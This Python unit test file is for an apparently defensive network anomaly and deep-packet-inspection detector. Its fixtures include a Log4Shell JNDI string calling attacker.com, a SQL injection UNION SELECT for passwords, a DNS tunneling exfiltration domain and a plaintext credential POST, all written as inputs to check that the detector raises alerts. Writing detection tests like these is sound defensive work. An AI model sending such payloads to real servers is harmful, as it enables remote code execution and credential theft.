"""
AetherScope: Automated Test Suite
=================================
Unit tests for sliding-window anomaly detection logic, dynamic statistical
Welford estimators, Z-score deviation triggers, Layer 7 DPI (DNS Tunneling,
Web Exploits, Credential Leaks), deduplication, and database persistence.
Compatible with both pytest and python -m unittest.
"""

import math
import shutil
import tempfile
import time
import unittest
from pathlib import Path

from config import AnomalyThresholds, BaselineConfig, DPIConfig
from database import DatabaseManager
from detector import AnomalyDetector, OnlineWelfordEstimator, calculate_shannon_entropy


class TestOnlineWelfordEstimator(unittest.TestCase):
    """Tests online numerical statistical estimation."""

    def test_welford_mean_and_variance(self):
        """Validates that Welford's algorithm calculates accurate mean and std dev."""
        estimator = OnlineWelfordEstimator(ewma_alpha=0.1)
        values = [10.0, 12.0, 23.0, 23.0, 16.0, 23.0, 21.0, 16.0]

        for val in values:
            estimator.update(val)

        expected_mean = sum(values) / len(values)
        self.assertTrue(math.isclose(estimator.mean, expected_mean, rel_tol=1e-3))
        self.assertGreater(estimator.std_dev, 0.0)

        # Test Z-score on known value
        z = estimator.z_score(expected_mean)
        self.assertLess(abs(z), 0.5)

        # Test Z-score on outlier
        z_outlier = estimator.z_score(100.0)
        self.assertGreater(z_outlier, 5.0)


class TestLayer7DPIEngine(unittest.TestCase):
    """Tests Deep Packet Inspection (DPI) and Layer 7 Threat Detection."""

    def setUp(self):
        self.thresholds = AnomalyThresholds(
            sliding_window_seconds=5.0,
            cleanup_interval_seconds=1.0,
            alert_cooldown_seconds=3.0,
            syn_flood_min_syn_count=10,
            syn_ack_ratio_threshold=2.5,
            syn_rate_per_sec_threshold=5.0,
            port_scan_distinct_ports_threshold=5,
            port_scan_window_seconds=5.0,
            volume_spike_multiplier=2.5,
            volume_spike_min_packets=10,
            ewma_alpha=0.3,
        )
        self.baseline_cfg = BaselineConfig(
            dynamic_mode_enabled=True,
            learning_period_seconds=1.0,  # Fast warmup for testing
            min_learning_samples=5,
            zscore_warning_threshold=2.5,
            zscore_critical_threshold=4.0,
            ewma_decay_alpha=0.1,
        )
        self.dpi_cfg = DPIConfig(
            dpi_enabled=True,
            dns_entropy_threshold=3.5,
            dns_query_len_threshold=40,
            enable_exploit_signatures=True,
            enable_credential_leak_detection=True,
        )
        self.detector = AnomalyDetector(
            thresholds=self.thresholds,
            baseline_cfg=self.baseline_cfg,
            dpi_cfg=self.dpi_cfg,
        )

    def test_shannon_entropy_calculation(self):
        """Validates entropy calculation on low vs high randomness strings."""
        low_entropy = calculate_shannon_entropy("aaaaaaaaaa")
        high_entropy = calculate_shannon_entropy("a8f3b9c0192e48b1104e7a")

        self.assertEqual(low_entropy, 0.0)  # Zero randomness
        self.assertGreater(high_entropy, 3.0)  # High randomness / encoded data

    def test_dns_tunneling_detection(self):
        """High-entropy, long subdomain queries should trigger DNS_TUNNELING alert."""
        now = time.time()
        tunnel_domain = "a8f3b9c0192e48b1104e7a889b.tunnel.exfil-c2.net"

        alerts = self.detector.process_packet({
            "timestamp": now,
            "src_ip": "192.168.1.188",
            "dst_ip": "8.8.8.8",
            "protocol": "UDP",
            "src_port": 53535,
            "dst_port": 53,
            "length": 120,
            "dns_query": tunnel_domain,
        })

        self.assertGreaterEqual(len(alerts), 1)
        dns_alert = alerts[0]
        self.assertEqual(dns_alert["alert_type"], "DNS_TUNNELING_EXFILTRATION")
        self.assertEqual(dns_alert["source_ip"], "192.168.1.188")
        self.assertGreaterEqual(dns_alert["details"]["shannon_entropy"], 3.5)

    def test_web_exploit_sqli_detection(self):
        """SQL injection payload in application text should trigger WEB_EXPLOIT alert."""
        now = time.time()
        sqli_payload = "GET /user?id=1' UNION SELECT username, password FROM users-- HTTP/1.1\r\nHost: target.local"

        alerts = self.detector.process_packet({
            "timestamp": now,
            "src_ip": "10.0.0.133",
            "dst_ip": "10.0.0.1",
            "protocol": "TCP",
            "src_port": 45000,
            "dst_port": 80,
            "length": 250,
            "tcp_flags": "PA",
            "payload_text": sqli_payload,
        })

        self.assertGreaterEqual(len(alerts), 1)
        exploit_alert = alerts[0]
        self.assertIn("WEB_EXPLOIT", exploit_alert["alert_type"])
        self.assertEqual(exploit_alert["source_ip"], "10.0.0.133")

    def test_log4shell_detection(self):
        """Log4Shell JNDI exploit string should trigger CRITICAL WEB_EXPLOIT alert."""
        now = time.time()
        log4j_payload = "GET /login HTTP/1.1\r\nUser-Agent: ${jndi:ldap://attacker.com/evil}\r\n\r\n"

        alerts = self.detector.process_packet({
            "timestamp": now,
            "src_ip": "10.0.0.150",
            "dst_ip": "10.0.0.1",
            "protocol": "TCP",
            "src_port": 45001,
            "dst_port": 8080,
            "length": 200,
            "tcp_flags": "PA",
            "payload_text": log4j_payload,
        })

        self.assertGreaterEqual(len(alerts), 1)
        alert = alerts[0]
        self.assertIn("LOG4SHELL", alert["alert_type"])
        self.assertEqual(alert["severity"], "CRITICAL")

    def test_credential_leak_detection(self):
        """Unencrypted passwords transmitted in payload should trigger DATA_LEAK alert."""
        now = time.time()
        cred_payload = "POST /api/login HTTP/1.1\r\n\r\nusername=admin&password=SuperSecretPassword123"

        alerts = self.detector.process_packet({
            "timestamp": now,
            "src_ip": "192.168.1.75",
            "dst_ip": "192.168.1.1",
            "protocol": "TCP",
            "src_port": 50000,
            "dst_port": 80,
            "length": 180,
            "tcp_flags": "PA",
            "payload_text": cred_payload,
        })

        self.assertGreaterEqual(len(alerts), 1)
        leak_alert = alerts[0]
        self.assertIn("DATA_LEAK", leak_alert["alert_type"])
        self.assertNotIn("SuperSecret", leak_alert["details"]["redacted_token"])


class TestAnomalyDetector(unittest.TestCase):
    """Tests core Layer 4 anomaly detection algorithms and dynamic statistical deviation."""

    def setUp(self):
        self.thresholds = AnomalyThresholds(
            sliding_window_seconds=5.0,
            cleanup_interval_seconds=1.0,
            alert_cooldown_seconds=3.0,
            syn_flood_min_syn_count=10,
            syn_ack_ratio_threshold=2.5,
            syn_rate_per_sec_threshold=5.0,
            port_scan_distinct_ports_threshold=5,
            port_scan_window_seconds=5.0,
            volume_spike_multiplier=2.5,
            volume_spike_min_packets=10,
            ewma_alpha=0.3,
        )
        self.baseline_cfg = BaselineConfig(
            dynamic_mode_enabled=True,
            learning_period_seconds=1.0,
            min_learning_samples=5,
            zscore_warning_threshold=2.5,
            zscore_critical_threshold=4.0,
            ewma_decay_alpha=0.1,
        )
        self.detector = AnomalyDetector(
            thresholds=self.thresholds,
            baseline_cfg=self.baseline_cfg,
        )

    def test_tcp_syn_flood_detection(self):
        """High SYN count with no ACKs should trigger TCP_SYN_FLOOD alert."""
        now = time.time()
        detected_alerts = []

        for i in range(20):
            alerts = self.detector.process_packet({
                "timestamp": now + (i * 0.02),
                "src_ip": "10.0.0.99",
                "dst_ip": "10.0.0.1",
                "protocol": "TCP",
                "src_port": 40000 + i,
                "dst_port": 443,
                "length": 60,
                "tcp_flags": "S",
            })
            detected_alerts.extend(alerts)

        self.assertGreaterEqual(len(detected_alerts), 1)
        syn_alert = detected_alerts[0]
        self.assertEqual(syn_alert["alert_type"], "TCP_SYN_FLOOD")
        self.assertEqual(syn_alert["source_ip"], "10.0.0.99")

    def test_port_scan_detection(self):
        """Probing multiple distinct destination ports should trigger PORT_SCAN alert."""
        now = time.time()
        detected_alerts = []
        scanner_ip = "172.16.0.45"

        ports = [21, 22, 23, 25, 80, 443, 8080, 3306]
        for idx, port in enumerate(ports):
            alerts = self.detector.process_packet({
                "timestamp": now + (idx * 0.05),
                "src_ip": scanner_ip,
                "dst_ip": "172.16.0.1",
                "protocol": "TCP",
                "src_port": 54321,
                "dst_port": port,
                "length": 60,
                "tcp_flags": "S",
            })
            detected_alerts.extend(alerts)

        self.assertGreaterEqual(len(detected_alerts), 1)
        scan_alert = detected_alerts[0]
        self.assertEqual(scan_alert["alert_type"], "PORT_SCAN")
        self.assertEqual(scan_alert["source_ip"], scanner_ip)


class TestDatabaseManager(unittest.TestCase):
    """Tests SQLite persistence layer and query functions."""

    def setUp(self):
        self.test_dir = tempfile.mkdtemp()
        self.db_path = Path(self.test_dir) / "test_ps.db"
        self.db = DatabaseManager(db_path=self.db_path)

    def tearDown(self):
        shutil.rmtree(self.test_dir, ignore_errors=True)

    def test_bulk_packet_insert_and_dns_query(self):
        """Verifies bulk packet insertion with Layer 7 metadata."""
        now = time.time()
        sample_packets = [
            {
                "timestamp": now - 5,
                "src_ip": "192.168.1.20",
                "dst_ip": "8.8.8.8",
                "protocol": "UDP",
                "src_port": 53535,
                "dst_port": 53,
                "length": 128,
                "tcp_flags": "",
                "dns_query": "example.com",
                "payload_text": "",
            },
        ]

        inserted = self.db.bulk_insert_packets(sample_packets)
        self.assertEqual(inserted, 1)

        dns_records = self.db.get_recent_dns_queries(limit=10)
        self.assertEqual(len(dns_records), 1)
        self.assertEqual(dns_records[0]["dns_query"], "example.com")


if __name__ == "__main__":
    unittest.main()
